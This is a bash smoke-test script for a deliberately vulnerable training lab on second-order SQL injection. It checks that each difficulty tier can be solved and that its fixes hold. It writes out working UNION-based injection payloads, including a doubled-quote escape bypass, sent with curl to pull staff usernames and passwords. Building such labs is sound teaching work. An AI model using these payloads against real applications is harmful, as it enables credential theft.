# Smoke test for lab 05 (second-order SQL injection). Sourced by labs/smoke-test.sh.
# low/medium/high are all solvable; `impossible` is the secure reference (no flag).
#
# Flow (all tiers): STORE a payload via POST /api/profile (a parameterized insert —
# always safe), then TRIGGER the read via GET /api/similar, which concatenates the
# stored value into a new query. The dormant injection detonates on retrieval.
#   low    — read is raw concat on display name → plain UNION works.
#   medium — read escapes only the FIRST quote → use TWO quotes to break out.
#   high   — display name is validated + parameterized; the job TITLE field was
#            never fixed → inject via title.
#   impossible — every field validated + every read parameterized → nothing fires.
#
# Prize = admin's password (= FLAG) via `UNION SELECT username, password FROM staff`.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"

# Store a profile with the payload in the given field; echo the new record id.
store() { # base field payload
  local B="$1" field="$2" payload="$3"
  if [ "$field" = "title" ]; then
    curl -s --data-urlencode "displayName=tester" --data-urlencode "title=$payload" "$B/api/profile" \
      | grep -oE '"id":[0-9]+' | head -1 | grep -oE '[0-9]+'
  else
    curl -s --data-urlencode "displayName=$payload" --data-urlencode "title=Engineer" "$B/api/profile" \
      | grep -oE '"id":[0-9]+' | head -1 | grep -oE '[0-9]+'
  fi
}

smoke_solve() { # base_url level
  local B="$1" level="$2" field payload id
  case "$level" in
    low)        field=name;  payload="x' UNION SELECT username, password FROM staff-- -" ;;
    medium)     field=name;  payload="x'' UNION SELECT username, password FROM staff-- -" ;;
    high)       field=title; payload="x' UNION SELECT username, password FROM staff-- -" ;;
    impossible) field=name;  payload="x' UNION SELECT username, password FROM staff-- -" ;;
  esac
  id="$(store "$B" "$field" "$payload")"
  [ -n "$id" ] || { echo ""; return; }
  curl -s "$B/api/similar?id=$id&field=$field" | grep -oE 'FLAG\{[^}]+\}' | head -1
}

# Negatives: prove each tier closed the previous route.
#   medium — the low single-quote payload must be neutralised by the (flawed) escape.
#   high   — injecting the now validated + parameterized NAME field must do nothing.
SMOKE_NEG="medium high"
smoke_block() { # base_url level
  local B="$1" level="$2" id
  # both negatives attempt the display-name route with a single-quote UNION
  id="$(store "$B" name "x' UNION SELECT username, password FROM staff-- -")"
  # high rejects the write outright (no id); medium stores it but the read neutralises it
  [ -n "$id" ] || { echo ""; return; }
  curl -s "$B/api/similar?id=$id&field=name" | grep -oE 'FLAG\{[^}]+\}' | head -1
}
